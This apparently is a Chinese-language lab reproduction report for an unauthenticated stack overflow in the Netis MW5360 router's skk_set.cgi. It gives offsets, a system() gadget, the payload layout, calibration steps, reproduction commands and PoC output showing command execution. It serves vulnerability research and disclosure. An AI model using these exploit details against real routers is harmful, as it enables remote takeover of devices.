# VULN-mw5360-70-rce-quickset-ssid2g —— Netis MW5360 V1.0.1.7563 skk_set.cgi quick_set/ssid2g 栈溢出到可控 $ra → system() 命令执行（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，基址 0x400000）→ `/cgi-bin/skk_set.cgi` →
  `skk_set` 0x419790 → `loop_set` 0x4193b4 → `CGI_SET_FUNC_MAP` 第 0 项
  `quick_set`（w1=`QuickStop` 0x416880 / w2=**`QuickAfter` 0x416b34** /
  w3=0x427f6c `"/bin/script/bridge.sh"`）→ `QuickAfter` 的
  `Base64decode`（PLT 0x42a370）写 `$fp+0x2c` 的 0x80 字节栈缓冲，无长度参数
- 类型：未认证栈缓冲区溢出（CWE-121）→ 覆写已保存的 `$ra`/`$fp` 为攻击者选定的
  32 位值 → 控制流劫持 → `jal system@plt`（0x429ca0）执行攻击者命令（CWE-94）。
  这是 **VULN-mw5360-07** 的同一条溢出（`QuickAfter` 的 `ssid2g`
  Base64decode），本轮把它从「只到崩溃（7.5 A:H）」推进到「可控 `$ra`/`$fp` →
  命令执行」；VULN-07 的原有条目和结论没有改动。
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，`quick_set=1`，`ssid2g` =
  base64(256 字节 payload)。payload 的 B+0x84 写 saved `$fp`、B+0x88 写
  saved `$ra`、B+0x90 保留 `$a1`（w3 指针 0x427f6c）、B+0xa0 放命令字符串；
  B = `$fp+0x2c`（解码缓冲地址）。
- 可观察现象（对照 → 触发）：
  - 对照：`quick_set=1&ssid2g=base64("abcdef")` → HTTP 200 body `["SUCCESS"]`，
    不写 marker 文件；
  - 触发：解码 256 字节，saved `$fp = B`，saved `$ra = 0x410238`
    （`addiu $t8,$fp,0xa0; move $a0,$t8; jal system@plt`）→
    `system("echo <REPRO_NONCE> > /tmp/mw5360_v70_pwn; kill -9 $PPID")`，
    文件 `/tmp/mw5360_v70_pwn` 内容 = 本次 `REPRO_NONCE`（PoC 用 `docker exec`
    在容器里读回比对）
- 证据（本目录）：
  - `evidence/VULN-mw5360-70-rce-quickset-ssid2g.pcap` —— 94 帧真实抓包，
    40744 字节，sha256 `732b72f601fdbb8b8c7df9c76cd9366e231726897162818ddbbece51b3c8ebaf`
  - `poc/vuln-mw5360-70-rce-quickset-ssid2g.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测效果：未认证、网络可达，通过栈溢出控制 `$ra` 并调用 `system()`
执行任意命令）：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8（Critical）**。
说明：本 lab 的 qemu-user guest 地址布局固定（无 ASLR），因此栈上 buffer 地址可
通过一条同形请求校准得到（§5.4）；真机是否有 ASLR / 同一地址是否可预测未测，
若不可预测 AC 需另评（§7）。

## 2. 前置条件与边界

- 不需要任何 Cookie：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被
  `IGD_GetCgiHandler` 0x407900 放行（flags=1，默认 `login_flag=0`），
  `skk_get.cgi` 的 routerState 返回 `"login_flag":"0"`。
- 不需要非默认配置：容器出厂 MIB 即可（`quick_set` 表项存在，无前提判断）。
- 需要知道栈上 buffer 的绝对地址：payload 的 saved `$fp` 要填 `B`，
  `B` 是 `QuickAfter` 里 `$fp+0x2c` 解码缓冲的地址。
  - qemu-user 下 guest 布局固定：实测栈映射恒为 `2aaac000-2b2ac000`（8 MiB），
    同一请求形状下 `B=0x2b2ab8f4` 每次一致（本 PoC 的 payload 长 256 字节、
    body 367 字节；改用 224 字节时是 0x2b2ab904，长度变了布局平移）。
  - PoC 先发一条**等长**的校准请求（saved `$ra` = 0x416d78，即 epilogue 的
    `jr $ra` 自循环，CGI 原地自旋），再用 `docker exec` 读 `/proc/<pid>/mem`
    的 8 MiB guest 栈映射、找到 16 字节签名（saved `$fp`=0x11111111、
    saved `$ra`=0x416d78、0x41414141、w3=0x427f6c）→ 得 B，kill 掉自旋进程，
    再发利用请求（saved `$ra` = 0x410238）。这是 lab 观测手段，真机需要另找地址
    泄露或可预测性。
  - 校准与利用两条请求必须**等长且同头**（body 都 367 字节；请求头都是
    `Content-Type` + `X-Repro-Nonce`，http.client 只另加 Host 与 Content-Length）。
    原因：CGI 环境变量（`CONTENT_LENGTH` 的十进制位数等）参与栈布局。
- 校准用的自旋 CGI 被 kill 后，`/tmp/lock_all.lock` 会留下；后续任何
  skk_set.cgi 会直接返回 `["LOCK"]`。PoC 在发利用请求前用 `docker exec`
  删除这个锁文件（lab-only 清理，这个锁是本次校准请求自己留下的）。
- 判定不靠 HTTP 状态码：触发请求也是 HTTP 200、body 为空；判据是容器里
  `/tmp/mw5360_v70_pwn` 的内容 == `REPRO_NONCE`。
- 命令末尾带 `kill -9 $PPID`（busybox ash 提供 `$PPID`）：`system()` 返回后会落进
  外层函数 0x410248 起的循环，不杀 CGI 会让它自旋；这条命令让 CGI 在完成 echo
  后立即自尽，PoC 也验证了该 CGI 进程已不在。
- 边界：只在 Docker lab（qemu-mipsel-static 11.1.2）验证；未测真机；未测已登录态；
  未对其他溢出点（VULN-41、VULN-47、VULN-09 等）做 RCE 利用。

## 3. 复现环境

- 镜像：`docker images` 自发现，tag `:1.0.1.7563`；digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 MW5360 V1.0.1.7563，sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器：`docker run -itdP --name mw5360_w7c73 <镜像>`（只发布 80/tcp；
  本次抓包用 `0.0.0.0:56631->80/tcp`，由 `docker port` 现查）
- 观测：`docker exec <容器> /hostbin/busybox ...`（`/proc/<pid>/mem` 读栈、
  `cat /tmp/mw5360_v70_pwn` 读 marker）；PoC 用 `docker ps` 按端口反查容器名
- 抓包：宿主机 `lo0`，filter `tcp port 56631`；PoC 走 127.0.0.1 且禁用 HTTP 代理

## 4. 复现步骤（可重跑）

```bash
export KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 0) 全新容器
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker rm -f mw5360_w7c73 2>/dev/null
docker run -itdP --name mw5360_w7c73 "$IMG"
PORT=$(docker port mw5360_w7c73 80/tcp | sed 's/.*://')
# 等 GET /login.html 返回 200

# 1) 抓包 + 严格验证（本次 pcap 就是这样抓到的）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-70-rce-quickset-ssid2g.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-70-rce-quickset-ssid2g \
    --iface lo0 --capture-port $PORT --max-secs 60 --json

# 2) 新容器 + 同一 nonce 回写 MANIFEST
docker rm -f mw5360_w7c74 2>/dev/null
docker run -itdP --name mw5360_w7c74 "$IMG"
PORT2=$(docker port mw5360_w7c74 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-70-rce-quickset-ssid2g.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-70-rce-quickset-ssid2g \
    --nonce RV-041a8e82682bdf06e7928080 --update-manifest
```

手工最小复现（校准 → 利用）：

```bash
# 校准：解码 256 字节，saved $ra=0x416d78 (jr $ra 自循环)，saved $fp=0x11111111，
#       B+0x90=0x427f6c；发后进程自旋 -> docker exec 读 /proc/<pid>/mem 找签名 -> 得 B
# 利用：saved $fp=B，saved $ra=0x410238，B+0x90=0x427f6c，命令放在 B+0xa0
# 最后 docker exec mw5360_w7c73 /hostbin/busybox cat /tmp/mw5360_v70_pwn
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-70-rce-quickset-ssid2g.pcap`；帧数 **94**；40744 字节；
  sha256 `732b72f601fdbb8b8c7df9c76cd9366e231726897162818ddbbece51b3c8ebaf`
- nonce：`RV-041a8e82682bdf06e7928080`（`MANIFEST.json` 的 `nonce`；PCAP 原始字节
  出现 **6** 次 = 本次 6 个 HTTP 请求的 `X-Repro-Nonce` 头，证明抓包来自这次运行）
- 抓包元数据：`evidence/MAP.tsv`（iface=lo0，filter=`tcp port 56631`，
  started 2026-12-18T21:26:49Z，stopped 2026-12-18T21:26:50Z）
- 逐流摘要（tshark `-d tcp.port==56631,http -Y http`）：

| frame | 内容 |
|---|---|
| 5 / 7 | `GET /login.html` → 200（5107 字节，boa 存活） |
| 17 / 37 | `GET /cgi-bin/skk_get.cgi?...app=routerState` → 200（`login_flag":"0"`） |
| 46 / 51 | `POST /cgi-bin/skk_set.cgi`（对照，Content-Length 27，`quick_set=1&ssid2g=YWJjZGVm`）→ 200 `["SUCCESS"]` |
| 61 / 64 | `POST /cgi-bin/skk_set.cgi`（**校准**，Content-Length 367，saved $ra=0x416d78）→ 200，body 空（自旋进程被 PoC kill） |
| 75 / 78 | `POST /cgi-bin/skk_set.cgi`（**利用**，Content-Length 367，saved $ra=0x410238）→ 200，body 空（含 `kill -9 $PPID` 自尽） |
| 87 / 89 | `GET /login.html` → 200（5107 字节，利用后 boa 仍活） |

  响应体（tshark `http.file_data`）：frame 51 = `5b2253554343455353225d`（`["SUCCESS"]`）；
  frame 64 / 78 为空；frame 7 / 89 = 5107 字节 login.html；frame 37 以
  `{"login_flag":"0","firstSetup":"0","model":...` 开头。
- 原始抓包已归档到 `evidence/`，原始缓存目录在归档后被插件清理（正常流程）。

### 5.2 PoC 输出（本次 nonce 的重跑，同等证据）

在全新容器 `mw5360_w7c74`（`0.0.0.0:56632->80/tcp`）上用同一 nonce 重跑：

```
target=127.0.0.1 port=56632 nonce=RV-041a8e82682bdf06e7928080
[PASS] baseline: GET /login.html -> 200: HTTP 200
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no Cookie sent): HTTP 200 login_flag=0
[PASS] lab: container publishing the port is found: mw5360_w7c74 (ok)
[PASS] baseline: marker file /tmp/mw5360_v70_pwn absent before the trigger: probe='ABSENT\n'
[PASS] control: POST skk_set.cgi quick_set=1&ssid2g=base64("abcdef") -> 200 ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: short ssid2g leaves the marker file absent: probe='ABSENT\n'
[info] body length=367 (calibration == exploit)
[PASS] calibration: spinning skk_set.cgi stack contains the signature; B measured: B=0x2b2ab8f4 pid=72
[info] /cgi-bin/skk_set.cgi response: HTTP 200 body=b''
[info] exploit body length=367
[info] /cgi-bin/skk_set.cgi response: HTTP 200 body=b''
[PASS] exploit: controlled $ra -> gadget jal system -> marker file written: marker='RV-041a8e82682bdf06e7928080' expected='RV-041a8e82682bdf06e7928080'
[PASS] exploit: exploited skk_set.cgi process is gone (killed via $PPID): remaining=[]
[PASS] after exploit: boa still serving /login.html -> 200: HTTP 200
REPRO_VERDICT: PASS unauthenticated POST skk_set.cgi quick_set=1 ssid2g=base64(256B) overflowed QuickAfter()'s 0x80 stack buffer at $fp+0x2c; saved $ra/$fp overwritten ($ra=0x410238 gadget: addiu t8,fp,0xa0; move a0,t8; jal system@0x429ca0), saved $fp=B -> a0=B+0xa0 ran the command in the decoded payload; /tmp/mw5360_v70_pwn == REPRO_NONCE (B=0x2b2ab8f4)
```

### 5.3 静态依据（`netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- `skk_set.cgi` 是 `IGD_CGI_FUN_MAP` 0x43a8c0 的 flags=1 表项 → `skk_set` 0x419790
  → `loop_set` 0x4193b4 遍历 `CGI_SET_FUNC_MAP` 0x43b2a0（20 字节表项
  `{name, w1, w2, w3, w4}`）。第 0 项：`name="quick_set"`，`w1=0x416880 (QuickStop)`，
  `w2=0x416b34 (QuickAfter)`，`w3=0x427f6c ("/bin/script/bridge.sh")`。
  loop_set 先调 w1(params,"quick_set")；返回 0 后调 `setTblList`，再调
  `w2(params, w3)` = **`QuickAfter(params, "/bin/script/bridge.sh")`**。
- `QuickAfter`（0x416b34）帧 0xb8：`sw $ra,0xb4($sp)`、`sw $fp,0xb0($sp)`：

```
00416b34  addiu $sp,$sp,-0xb8
00416b38  sw $ra,0xb4($sp)
00416b3c  sw $fp,0xb0($sp)
00416b40  move $fp,$sp
00416b44  sw $a0,0xb8($fp)        ; params 指针
00416b48  sw $a1,0xbc($fp)        ; w3 = 0x427f6c
00416bf4  get_form_value(params,"ssid2g")          ; 字符串 0x427bcc
00416c18  addiu $t8,$fp,0x2c ; move $a0,$t8 ; lw $a1,0x24($fp) ;
          jal Base64decode (PLT 0x42a370)            ; dst=$fp+0x2c，无长度参数
00416c38  jal strcpy   ($fp+0x2c -> *(0x43b8e0)+0x62ca)
00416c70  memset($fp+0x2c, 0, 0x80)
00416c94  apmib_get(0x159, $fp+0x2c)
00416d34  lw $t8,0xbc($fp)        ; w3 指针在这里又被读出来，给 0x416d58 的
00416d58  jal RunSystemCmd         ; RunSystemCmd 用
00416d68  move $sp,$fp
00416d6c  lw $ra,0xb4($sp)
00416d70  lw $fp,0xb0($sp)
00416d74  addiu $sp,$sp,0xb8
00416d78  jr $ra
```

- 令 B = `$fp+0x2c`（解码缓冲）。帧几何：
  - B+0x000..B+0x07f = 0x80 字节缓冲；
  - **B+0x84 = saved `$fp`（`$fp+0xb0`）**；**B+0x88 = saved `$ra`（`$fp+0xb4`）**；
  - **B+0x90 = `QuickAfter` 的已保存 `$a1`（w3 = 0x427f6c）**——0x416d34 会再读它，
    所以 payload 必须把该 4 字节恢复为 0x427f6c，否则 `RunSystemCmd` 解引用
    0x41414141 立即 SIGSEGV（实测首轮校准就是这么挂的，见 §5.4）；
  - B+0xa0 = 命令字符串；epilogue 之后 `$sp = 老 $fp + 0xb8 = B + 0x8c`。
  - `Base64decode` 写 N 个解码字节 + 1 个 NUL：N = 0x100 = 256 时覆盖到 B+0xff，
    足以写满 saved `$fp`/`$ra` 与 w3 槽并把命令放到 B+0xa0。
- gadget（netis.cgi 自己的 .text）：

```
00410238  addiu $t8,$fp,0xa0
0041023c  move  $a0,$t8
00410240  jal   0x429ca0        ; system@plt
```

  取 saved `$fp = B` 时 `$a0 = $fp+0xa0 = B+0xa0`，即 payload 里的命令字符串
  （B+0xa0 在 epilogue 后的 `$sp = B+0x8c` 之上，`system()` 自己的栈帧不会盖掉它）。
  PLT：`system` 0x429ca0、`shell_exec` 0x429c70、`RunSystemCmd` 0x42a3a0。
- `system()` 返回后会落进外层循环（0x410248 起），所以命令里带 `kill -9 $PPID`
  让 CGI 在 echo 后立即结束（实测“被利用的 CGI 已不在”）。
- 与 VULN-49 的区别：VULN-49 是 `/cgi-bin/login.cgi` → `login()` 0x421858 的
  `password` 溢出（帧 0x130、B=`$fp+0x28`、saved `$ra` 在 B+0x104、saved `$fp`
  取 B+0xa0）；本条是 `/cgi-bin/skk_set.cgi` → `quick_set` → `QuickAfter` 0x416b34
  的 `ssid2g` 溢出（帧 0xb8、B=`$fp+0x2c`、saved `$ra` 在 B+0x88、saved `$fp` 取 B、
  还要保留 B+0x90 的 w3 参数槽）。两者入口、handler、参数名与帧布局都不同。

### 5.4 地址校准的第一手观测（lab 辅助，不属抓包）

- qemu-user guest 栈映射：`2aaac000-2b2ac000 rw-p`（8 MiB），多次运行不变。
- 256 字节 payload：校准请求后自旋进程的栈里，签名（0x11111111 / 0x416d78 /
  0x41414141 / 0x427f6c）位于 0x2b2ab978（= B+0x84，B=0x2b2ab8f4）；
  两次相同请求都是 `B=0x2b2ab8f4`。224 字节 payload 时 `B=0x2b2ab904`（长度敏感）。
- 首次校准（未恢复 B+0x90 的 w3 槽）在 qemu -strace 下看到
  `--- SIGSEGV {si_signo=SIGSEGV, si_code=1, si_addr=0x41414141} ---`，
  发生在最后一个 `RunSystemCmd`（0x416d58）取 w3 参数时 → 证明确实是
  0x416d34 `lw $t8,0xbc($fp)` 读到了被 payload 覆盖的 `$a1`。
  把 B+0x90 写回 0x427f6c 后，校准请求变成 epilogue 自旋（`timeout 3` 下 rc=143，
  进程一直在跑），证明 epilogue 的 saved `$ra`/`$fp` 已受控。
- 校准自旋后 kill 掉 CGI、删除 `/tmp/lock_all.lock`（校准请求留下的锁）再发利用请求。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `GET /login.html` | 200 | 200 |
| 未登录态 | `skk_get.cgi?...app=routerState` | `login_flag=0` | `login_flag=0` |
| 基线 | marker 文件 `/tmp/mw5360_v70_pwn` | 不存在 | ABSENT |
| 对照 | `quick_set=1&ssid2g=base64("abcdef")` | 200 `["SUCCESS"]`，不写 marker | `["SUCCESS"]`，marker 仍 ABSENT |
| 校准 | 解码 256 字节，saved $ra=0x416d78，$fp=0x11111111，w3 槽=0x427f6c | CGI 自旋，栈里签名可定位，得 B | B=0x2b2ab8f4 |
| 触发 | 解码 256 字节，saved $ra=0x410238，$fp=B，w3 槽=0x427f6c，命令在 B+0xa0 | `system()` 执行 echo+kill，marker=nonce | marker == `RV-041a8e...` |
| 收尾 | 被利用的 CGI | 已被 `kill -9 $PPID` 结束 | remaining=[] |
| 服务存活 | 利用后 `GET /login.html` | 200 | 200（5107 字节） |

判定：同时满足「对照不触发 + 校准得 B + 利用后 marker == REPRO_NONCE + CGI 退出 +
boa 存活」→ PASS（repro-verify.sh 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **真机未测**：只在 Docker lab（qemu-user 11.1.2）验证。真机栈地址是否可预测
  （ASLR/内核版本）未知——本 lab 用 `/proc/<pid>/mem` 读栈，qemu-user 布局固定；
  若真机 ASLR 打开且没有 leak，AC 不一定是 L（CVSS 9.8 是 `AC:L`，按 lab 实测）。
- **地址校准依赖 lab 观测通道**：`/proc/<pid>/mem`（docker exec）是 lab 辅助，真机
  没有；报告不声称真机可直接复现同一地址。
- **未测已登录态**（同路径在登录态下也走同一 handler，但未验证）。
- **未对其余栈溢出点做 RCE**：VULN-41（loop_setTbl type16）、VULN-47
  （set_br_host_vendor）、VULN-09（rep_check）、VULN-06/22/30/38/48 等只证了崩溃或
  越界写，本轮没有再升级。
- **未穷举 payload 长度/头长度的全部边界**：只验证 256 字节（B=0x2b2ab8f4）与
  224 字节（B=0x2b2ab904）两种等长形状。
- CVSS 的 C/I 假设「任意命令以 CGI 身份执行」已实测（写文件内容=nonce）；未验证
  读任意数据/改配置等更高影响。
- 抓包重跑时第一次的 PCAP 在 82 帧处截断（缺最后的 `GET /login.html`），
  重新抓包后为 94 帧完整版（本报告引用的就是 94 帧版）。

## 8. 参考

- 同固件既有条目：`REPORT-VULN-mw5360-07-stkof-quickset-ssid2g.md`（同一
  `QuickAfter` `ssid2g` 溢出，仅证崩溃）、`REPORT-VULN-mw5360-49-rce-login-stkof-system.md`
  （login.cgi password 溢出到 RCE，uClibc/qemu 下同法校准）
- 静态工具：`agents/main_lead/dis2.py` 与 `netis.cgi.dis`
- 相关 PLT：`system` 0x429ca0、`shell_exec` 0x429c70、`RunSystemCmd` 0x42a3a0
  （`agents/main_lead/plt_stubs.json`）
